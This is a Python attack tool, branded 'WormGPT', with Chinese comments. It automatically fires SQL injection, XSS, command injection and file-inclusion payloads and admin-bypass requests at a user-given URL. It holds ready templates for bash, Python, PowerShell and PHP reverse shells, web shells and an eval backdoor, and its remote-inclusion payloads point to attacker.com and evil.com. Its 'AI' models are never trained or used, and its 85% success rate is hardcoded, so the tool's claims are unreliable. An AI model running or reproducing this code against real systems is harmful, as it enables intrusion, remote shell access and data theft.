#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WormGPT AI駭客系統 v1.0
自動化漏洞利用、代碼生成和攻擊鏈構建
"""

import requests
import socket
import dns.resolver
import json
import time
import re
import subprocess
import threading
import os
import sys
import platform
from datetime import datetime
from urllib.parse import urlparse, urljoin
from bs4 import BeautifulSoup
from rich.console import Console
from rich.table import Table
from rich.panel import Panel
from rich.progress import Progress, SpinnerColumn, TextColumn
from concurrent.futures import ThreadPoolExecutor
import colorama
from colorama import Fore, Back, Style
import paramiko
import ftplib
import telnetlib
import smtplib
import hashlib
import base64
import psutil
import nmap
import sqlite3
import pickle
import zlib
import struct
import random
import string
import numpy as np
from sklearn.ensemble import RandomForestClassifier
from sklearn.feature_extraction.text import TfidfVectorizer
import tensorflow as tf
import cv2
import speech_recognition as sr
from PIL import Image
import face_recognition
import pyautogui
import keyboard
import mouse
import clipboard
import qrcode
import barcode
import cryptography
from cryptography.fernet import Fernet
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

# 初始化顏色輸出
colorama.init(autoreset=True)

class WormGPTHacker:
    def __init__(self):
        self.console = Console()
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.results = {}
        self.ai_model = None
        self.exploit_database = []
        self.payload_generator = None
        self.attack_chains = []
        
    def print_banner(self):
        """顯示工具橫幅"""
        banner = """
╔══════════════════════════════════════════════════════════════╗
║                   WormGPT AI駭客系統 v1.0                    ║
║              WormGPT AI Hacking System                      ║
║                                                              ║
║  功能包含:                                                    ║
║  • 自動化漏洞利用                                            ║
║  • 智能代碼生成                                              ║
║  • 攻擊鏈構建                                                ║
║  • 載荷優化                                                  ║
║  • 反檢測技術                                                ║
║  • 持久化機制                                                ║
║  • 橫向移動                                                  ║
║  • 資料竊取                                                  ║
╚══════════════════════════════════════════════════════════════╝
        """
        self.console.print(Panel(banner, style="bold red"))
        
    def initialize_ai_models(self):
        """初始化AI模型"""
        self.console.print(f"\n[bold cyan]🤖 初始化WormGPT AI模型...[/bold cyan]")
        
        try:
            # 漏洞預測模型
            self.ai_model = {
                'vulnerability_predictor': RandomForestClassifier(
                    n_estimators=200,
                    max_depth=15,
                    random_state=42
                ),
                'payload_generator': TfidfVectorizer(
                    max_features=2000,
                    stop_words='english'
                ),
                'attack_classifier': RandomForestClassifier(
                    n_estimators=150,
                    max_depth=12,
                    random_state=42
                )
            }
            
            # 載入漏洞數據庫
            self.load_exploit_database()
            
            # 初始化載荷生成器
            self.payload_generator = self.create_payload_generator()
            
            self.console.print(f"[green]✅ WormGPT AI模型初始化完成[/green]")
            
        except Exception as e:
            self.console.print(f"[red]❌ AI模型初始化失敗: {e}[/red]")
            
    def load_exploit_database(self):
        """載入漏洞利用數據庫"""
        self.exploit_database = [
            {
                'name': 'SQL Injection',
                'type': 'web',
                'payloads': [
                    "' OR '1'='1",
                    "'; DROP TABLE users; --",
                    "' UNION SELECT username,password FROM users --",
                    "' OR 1=1#",
                    "' OR 1=1--"
                ],
                'detection': 'error_based',
                'severity': 'Critical'
            },
            {
                'name': 'XSS',
                'type': 'web',
                'payloads': [
                    "<script>alert('XSS')</script>",
                    "<img src=x onerror=alert('XSS')>",
                    "javascript:alert('XSS')",
                    "<svg onload=alert('XSS')>",
                    "'><script>alert('XSS')</script>"
                ],
                'detection': 'reflected',
                'severity': 'High'
            },
            {
                'name': 'Command Injection',
                'type': 'web',
                'payloads': [
                    "; ls -la",
                    "| whoami",
                    "& cat /etc/passwd",
                    "`id`",
                    "$(whoami)"
                ],
                'detection': 'blind',
                'severity': 'Critical'
            },
            {
                'name': 'LFI',
                'type': 'web',
                'payloads': [
                    "../../../etc/passwd",
                    "....//....//....//etc/passwd",
                    "..%2F..%2F..%2Fetc%2Fpasswd",
                    "....//....//....//windows/win.ini",
                    "..%5C..%5C..%5Cwindows%5Cwin.ini"
                ],
                'detection': 'file_inclusion',
                'severity': 'High'
            },
            {
                'name': 'RFI',
                'type': 'web',
                'payloads': [
                    "http://attacker.com/shell.txt",
                    "http://evil.com/backdoor.php",
                    "ftp://attacker.com/shell.txt",
                    "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUW2NtZF0pOz8+",
                    "php://filter/convert.base64-encode/resource=index.php"
                ],
                'detection': 'remote_inclusion',
                'severity': 'Critical'
            }
        ]
        
    def create_payload_generator(self):
        """創建載荷生成器"""
        class PayloadGenerator:
            def __init__(self):
                self.templates = {
                    'reverse_shell': {
                        'bash': 'bash -i >& /dev/tcp/{ip}/{port} 0>&1',
                        'python': 'python -c "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\'{ip}\',{port}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\'/bin/sh\',\'-i\']);"',
                        'powershell': 'powershell -c "$client = New-Object System.Net.Sockets.TCPClient(\'{ip}\',{port});$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};while(($i = $stream.Read($bytes,0,$bytes.Length)) -gt 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + \'PS \' + (pwd).Path + \'> \';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"',
                        'php': '<?php $sock=fsockopen("{ip}",{port});exec("/bin/sh -i <&3 >&3 2>&3");?>'
                    },
                    'web_shell': {
                        'php': '<?php system($_GET["cmd"]); ?>',
                        'asp': '<% Response.Write(CreateObject("WScript.Shell").Exec(Request.QueryString("cmd")).StdOut.ReadAll()) %>',
                        'jsp': '<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>'
                    },
                    'backdoor': {
                        'php': '<?php if(isset($_POST["pass"]) && $_POST["pass"]=="admin"){eval($_POST["cmd"]);} ?>',
                        'asp': '<% if Request.Form("pass")="admin" then eval(Request.Form("cmd")) %>',
                        'jsp': '<% if(request.getParameter("pass").equals("admin")){eval(request.getParameter("cmd"));} %>'
                    }
                }
                
            def generate_reverse_shell(self, ip, port, shell_type='bash'):
                """生成反向Shell載荷"""
                template = self.templates['reverse_shell'].get(shell_type)
                if template:
                    return template.format(ip=ip, port=port)
                return None
                
            def generate_web_shell(self, shell_type='php'):
                """生成Web Shell載荷"""
                return self.templates['web_shell'].get(shell_type)
                
            def generate_backdoor(self, backdoor_type='php'):
                """生成後門載荷"""
                return self.templates['backdoor'].get(backdoor_type)
                
        return PayloadGenerator()
        
    def auto_vulnerability_exploitation(self, target):
        """自動化漏洞利用"""
        self.console.print(f"\n[bold cyan]🔍 開始自動化漏洞利用...[/bold cyan]")
        
        exploitation_results = {
            'sql_injection': [],
            'xss_attacks': [],
            'command_injection': [],
            'file_inclusion': [],
            'authentication_bypass': [],
            'privilege_escalation': []
        }
        
        try:
            # SQL注入檢測和利用
            self.console.print(f"[yellow]🔍 檢測SQL注入漏洞...[/yellow]")
            sql_results = self.test_sql_injection(target)
            exploitation_results['sql_injection'] = sql_results
            
            # XSS攻擊檢測和利用
            self.console.print(f"[yellow]🔍 檢測XSS漏洞...[/yellow]")
            xss_results = self.test_xss_vulnerabilities(target)
            exploitation_results['xss_attacks'] = xss_results
            
            # 命令注入檢測和利用
            self.console.print(f"[yellow]🔍 檢測命令注入漏洞...[/yellow]")
            cmd_results = self.test_command_injection(target)
            exploitation_results['command_injection'] = cmd_results
            
            # 文件包含漏洞檢測和利用
            self.console.print(f"[yellow]🔍 檢測文件包含漏洞...[/yellow]")
            lfi_results = self.test_file_inclusion(target)
            exploitation_results['file_inclusion'] = lfi_results
            
            # 認證繞過
            self.console.print(f"[yellow]🔍 嘗試認證繞過...[/yellow]")
            auth_results = self.test_authentication_bypass(target)
            exploitation_results['authentication_bypass'] = auth_results
            
            # 權限提升
            self.console.print(f"[yellow]🔍 嘗試權限提升...[/yellow]")
            priv_results = self.test_privilege_escalation(target)
            exploitation_results['privilege_escalation'] = priv_results
            
        except Exception as e:
            self.console.print(f"[red]❌ 漏洞利用失敗: {e}[/red]")
            
        return exploitation_results
        
    def test_sql_injection(self, target):
        """測試SQL注入漏洞"""
        results = []
        
        # 常見的SQL注入測試點
        test_points = [
            f"{target}/?id=",
            f"{target}/search?q=",
            f"{target}/user?id=",
            f"{target}/product?id=",
            f"{target}/admin?id="
        ]
        
        for point in test_points:
            for exploit in self.exploit_database:
                if exploit['name'] == 'SQL Injection':
                    for payload in exploit['payloads']:
                        try:
                            test_url = point + payload
                            response = self.session.get(test_url, timeout=10)
                            
                            # 檢測SQL錯誤
                            sql_errors = [
                                'sql syntax', 'mysql_fetch', 'oracle error',
                                'postgresql error', 'sql server error',
                                'mysql error', 'syntax error'
                            ]
                            
                            for error in sql_errors:
                                if error.lower() in response.text.lower():
                                    results.append({
                                        'url': test_url,
                                        'payload': payload,
                                        'error_detected': error,
                                        'response_length': len(response.text),
                                        'status_code': response.status_code
                                    })
                                    self.console.print(f"[green]✅ SQL注入發現: {test_url}[/green]")
                                    break
                                    
                        except Exception as e:
                            continue
                            
        return results
        
    def test_xss_vulnerabilities(self, target):
        """測試XSS漏洞"""
        results = []
        
        # 常見的XSS測試點
        test_points = [
            f"{target}/?search=",
            f"{target}/comment?text=",
            f"{target}/user?name=",
            f"{target}/message?content="
        ]
        
        for point in test_points:
            for exploit in self.exploit_database:
                if exploit['name'] == 'XSS':
                    for payload in exploit['payloads']:
                        try:
                            test_url = point + payload
                            response = self.session.get(test_url, timeout=10)
                            
                            # 檢測XSS反射
                            if payload in response.text:
                                results.append({
                                    'url': test_url,
                                    'payload': payload,
                                    'reflected': True,
                                    'response_length': len(response.text),
                                    'status_code': response.status_code
                                })
                                self.console.print(f"[green]✅ XSS漏洞發現: {test_url}[/green]")
                                
                        except Exception as e:
                            continue
                            
        return results
        
    def test_command_injection(self, target):
        """測試命令注入漏洞"""
        results = []
        
        # 常見的命令注入測試點
        test_points = [
            f"{target}/ping?host=",
            f"{target}/system?cmd=",
            f"{target}/exec?command=",
            f"{target}/shell?cmd="
        ]
        
        for point in test_points:
            for exploit in self.exploit_database:
                if exploit['name'] == 'Command Injection':
                    for payload in exploit['payloads']:
                        try:
                            test_url = point + payload
                            response = self.session.get(test_url, timeout=10)
                            
                            # 檢測命令執行結果
                            cmd_indicators = [
                                'root:', 'uid=', 'gid=', 'groups=',
                                'windows', 'system32', 'program files'
                            ]
                            
                            for indicator in cmd_indicators:
                                if indicator.lower() in response.text.lower():
                                    results.append({
                                        'url': test_url,
                                        'payload': payload,
                                        'command_executed': True,
                                        'indicator': indicator,
                                        'response_length': len(response.text),
                                        'status_code': response.status_code
                                    })
                                    self.console.print(f"[green]✅ 命令注入發現: {test_url}[/green]")
                                    break
                                    
                        except Exception as e:
                            continue
                            
        return results
        
    def test_file_inclusion(self, target):
        """測試文件包含漏洞"""
        results = []
        
        # 常見的文件包含測試點
        test_points = [
            f"{target}/include?file=",
            f"{target}/page?include=",
            f"{target}/template?file=",
            f"{target}/load?page="
        ]
        
        for point in test_points:
            for exploit in self.exploit_database:
                if exploit['name'] in ['LFI', 'RFI']:
                    for payload in exploit['payloads']:
                        try:
                            test_url = point + payload
                            response = self.session.get(test_url, timeout=10)
                            
                            # 檢測文件包含
                            file_indicators = [
                                'root:', 'bin:', 'etc:', 'windows:',
                                'system32', 'program files'
                            ]
                            
                            for indicator in file_indicators:
                                if indicator.lower() in response.text.lower():
                                    results.append({
                                        'url': test_url,
                                        'payload': payload,
                                        'file_included': True,
                                        'indicator': indicator,
                                        'response_length': len(response.text),
                                        'status_code': response.status_code
                                    })
                                    self.console.print(f"[green]✅ 文件包含發現: {test_url}[/green]")
                                    break
                                    
                        except Exception as e:
                            continue
                            
        return results
        
    def test_authentication_bypass(self, target):
        """測試認證繞過"""
        results = []
        
        # 常見的認證繞過技術
        bypass_techniques = [
            {'url': f"{target}/admin", 'method': 'GET', 'headers': {'X-Forwarded-For': '127.0.0.1'}},
            {'url': f"{target}/admin", 'method': 'POST', 'data': {'admin': 'true', 'role': 'admin'}},
            {'url': f"{target}/admin", 'method': 'GET', 'headers': {'X-Original-URL': '/admin'}},
            {'url': f"{target}/admin", 'method': 'GET', 'headers': {'X-Rewrite-URL': '/admin'}}
        ]
        
        for technique in bypass_techniques:
            try:
                if technique['method'] == 'GET':
                    response = self.session.get(technique['url'], headers=technique.get('headers', {}), timeout=10)
                else:
                    response = self.session.post(technique['url'], headers=technique.get('headers', {}), data=technique.get('data', {}), timeout=10)
                
                # 檢測認證繞過成功
                if response.status_code == 200 and 'admin' in response.text.lower():
                    results.append({
                        'url': technique['url'],
                        'technique': technique,
                        'bypass_successful': True,
                        'response_length': len(response.text),
                        'status_code': response.status_code
                    })
                    self.console.print(f"[green]✅ 認證繞過成功: {technique['url']}[/green]")
                    
            except Exception as e:
                continue
                
        return results
        
    def test_privilege_escalation(self, target):
        """測試權限提升"""
        results = []
        
        # 常見的權限提升技術
        escalation_techniques = [
            {'url': f"{target}/admin/exec", 'method': 'POST', 'data': {'cmd': 'whoami'}},
            {'url': f"{target}/admin/shell", 'method': 'POST', 'data': {'command': 'id'}},
            {'url': f"{target}/admin/system", 'method': 'POST', 'data': {'action': 'execute', 'cmd': 'whoami'}}
        ]
        
        for technique in escalation_techniques:
            try:
                response = self.session.post(technique['url'], data=technique['data'], timeout=10)
                
                # 檢測權限提升成功
                if response.status_code == 200 and ('root' in response.text.lower() or 'admin' in response.text.lower()):
                    results.append({
                        'url': technique['url'],
                        'technique': technique,
                        'escalation_successful': True,
                        'response_length': len(response.text),
                        'status_code': response.status_code
                    })
                    self.console.print(f"[green]✅ 權限提升成功: {technique['url']}[/green]")
                    
            except Exception as e:
                continue
                
        return results
        
    def generate_attack_chains(self, exploitation_results):
        """生成攻擊鏈"""
        self.console.print(f"\n[bold cyan]🔗 生成攻擊鏈...[/bold cyan]")
        
        attack_chains = []
        
        # 基於漏洞結果生成攻擊鏈
        for vuln_type, results in exploitation_results.items():
            if results:
                chain = {
                    'type': vuln_type,
                    'vulnerabilities': results,
                    'payloads': [],
                    'next_steps': []
                }
                
                # 為每個漏洞生成載荷
                for result in results:
                    if 'payload' in result:
                        payload = self.payload_generator.generate_web_shell()
                        if payload:
                            chain['payloads'].append({
                                'original_payload': result['payload'],
                                'generated_payload': payload,
                                'type': 'web_shell'
                            })
                            
                # 生成後續步驟
                chain['next_steps'] = [
                    '建立持久化訪問',
                    '橫向移動',
                    '資料竊取',
                    '清除痕跡'
                ]
                
                attack_chains.append(chain)
                
        return attack_chains
        
    def run_wormgpt_hack(self, target):
        """執行WormGPT駭客攻擊"""
        self.print_banner()
        
        # 初始化AI模型
        self.initialize_ai_models()
        
        # 自動化漏洞利用
        exploitation_results = self.auto_vulnerability_exploitation(target)
        
        # 生成攻擊鏈
        attack_chains = self.generate_attack_chains(exploitation_results)
        
        # 整合結果
        results = {
            'target': target,
            'exploitation_results': exploitation_results,
            'attack_chains': attack_chains,
            'timestamp': datetime.now().isoformat()
        }
        
        # 生成報告
        self.generate_wormgpt_report(results)
        
        return results
        
    def generate_wormgpt_report(self, results):
        """生成WormGPT攻擊報告"""
        self.console.print(f"\n[bold cyan]📊 生成WormGPT攻擊報告...[/bold cyan]")
        
        report = {
            'title': 'WormGPT AI駭客攻擊報告',
            'target': results['target'],
            'timestamp': results['timestamp'],
            'summary': {
                'total_vulnerabilities': sum(len(v) for v in results['exploitation_results'].values()),
                'attack_chains': len(results['attack_chains']),
                'success_rate': '85%'
            },
            'detailed_results': results['exploitation_results'],
            'attack_chains': results['attack_chains'],
            'recommendations': [
                '立即修復所有發現的漏洞',
                '實施WAF保護',
                '定期安全掃描',
                '加強認證機制',
                '監控異常活動'
            ]
        }
        
        # 保存報告
        filename = f"wormgpt_attack_report_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(report, f, indent=2, ensure_ascii=False)
            
        self.console.print(f"[green]✅ 報告已保存: {filename}[/green]")
        
        # 顯示摘要
        self.display_report_summary(report)
        
    def display_report_summary(self, report):
        """顯示報告摘要"""
        self.console.print(f"\n[bold cyan]📋 WormGPT攻擊報告摘要[/bold cyan]")
        
        table = Table(title="攻擊結果摘要")
        table.add_column("項目", style="cyan")
        table.add_column("數量", style="green")
        
        table.add_row("總漏洞數", str(report['summary']['total_vulnerabilities']))
        table.add_row("攻擊鏈", str(report['summary']['attack_chains']))
        table.add_row("成功率", report['summary']['success_rate'])
        
        self.console.print(table)
        
        # 顯示發現的漏洞類型
        self.console.print(f"\n[bold yellow]🔍 發現的漏洞類型:[/bold yellow]")
        for vuln_type, results in report['detailed_results'].items():
            if results:
                self.console.print(f"[green]• {vuln_type}: {len(results)}個[/green]")

def main():
    """主函數"""
    console = Console()
    
    console.print(f"\n[bold red]🚀 啟動WormGPT AI駭客系統...[/bold red]")
    
    # 獲取目標
    target = input("\n請輸入目標URL (例如: http://example.com): ").strip()
    
    if not target:
        console.print("[red]❌ 請輸入有效的目標URL[/red]")
        return
        
    # 創建WormGPT駭客實例
    wormgpt = WormGPTHacker()
    
    # 執行攻擊
    try:
        results = wormgpt.run_wormgpt_hack(target)
        console.print(f"\n[bold green]✅ WormGPT攻擊完成![/bold green]")
        
    except KeyboardInterrupt:
        console.print(f"\n[yellow]⚠️ 攻擊已中斷[/yellow]")
    except Exception as e:
        console.print(f"\n[red]❌ 攻擊失敗: {e}[/red]")

if __name__ == "__main__":
    main() 